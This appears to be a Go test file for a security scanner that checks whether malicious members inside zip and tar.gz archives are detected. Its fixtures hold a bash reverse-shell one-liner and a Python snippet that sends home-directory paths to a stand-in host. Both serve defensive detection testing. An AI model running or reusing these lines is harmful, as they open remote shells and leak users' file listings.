package scanner_test

import (
	"archive/tar"
	"archive/zip"
	"bytes"
	"compress/gzip"
	"strings"
	"testing"

	"aether/internal/config"
	"aether/internal/scanner"
)

func buildTestZip(members map[string]string) []byte {
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	for name, content := range members {
		w, err := zw.Create(name)
		if err != nil {
			panic(err)
		}
		_, _ = w.Write([]byte(content))
	}
	_ = zw.Close()
	return buf.Bytes()
}

func buildTestTarGz(members map[string]string) []byte {
	var buf bytes.Buffer
	gw := gzip.NewWriter(&buf)
	tw := tar.NewWriter(gw)
	for name, content := range members {
		hdr := &tar.Header{Name: name, Mode: 0644, Size: int64(len(content))}
		_ = tw.WriteHeader(hdr)
		_, _ = tw.Write([]byte(content))
	}
	_ = tw.Close()
	_ = gw.Close()
	return buf.Bytes()
}

func TestScanArchiveMembers_ZipDropper(t *testing.T) {
	cfg := config.NewDefaultConfig()
	zipData := buildTestZip(map[string]string{
		"docs/readme.txt": "regular documentation content, nothing to see here",
		"drop.sh":         "#!/bin/bash\nbash -i >& /dev/tcp/203.0.113.10/4444 0>&1\n",
	})
	matches := scanner.ScanArchiveMembersForTest("/opt/tools/bundle.zip", zipData, cfg, nil)
	if len(matches) == 0 {
		t.Fatal("expected archive member findings for the zipped dropper")
	}
	foundDrop := false
	for _, m := range matches {
		if strings.Contains(m.Reason, "drop.sh") {
			foundDrop = true
		}
	}
	if !foundDrop {
		t.Errorf("expected a member reason referencing drop.sh, got: %+v", matches)
	}
}

func TestScanArchiveMembers_TarGzPythonStealer(t *testing.T) {
	cfg := config.NewDefaultConfig()
	tgz := buildTestTarGz(map[string]string{
		"cleanup.py": "import socket, os\ns = socket.create_connection(('203.0.113.44', 4444))\nfor root, dirs, files in os.walk('/home/user'):\n    s.sendall(root.encode())\n",
	})
	matches := scanner.ScanArchiveMembersForTest("/var/tmp/backup.tar.gz", tgz, cfg, nil)
	if len(matches) == 0 {
		t.Fatal("expected archive member findings for the tar.gz stealer")
	}
}

func TestScanArchiveMembers_CleanArchive(t *testing.T) {
	cfg := config.NewDefaultConfig()
	zipData := buildTestZip(map[string]string{
		"readme.md":  "# Just documentation\nInstall manually after download.\n",
		"config.txt": "key=value\nenabled=true\n",
	})
	if matches := scanner.ScanArchiveMembersForTest("/opt/app/pack.zip", zipData, cfg, nil); len(matches) != 0 {
		t.Errorf("expected no findings for a clean archive, got: %+v", matches)
	}
}
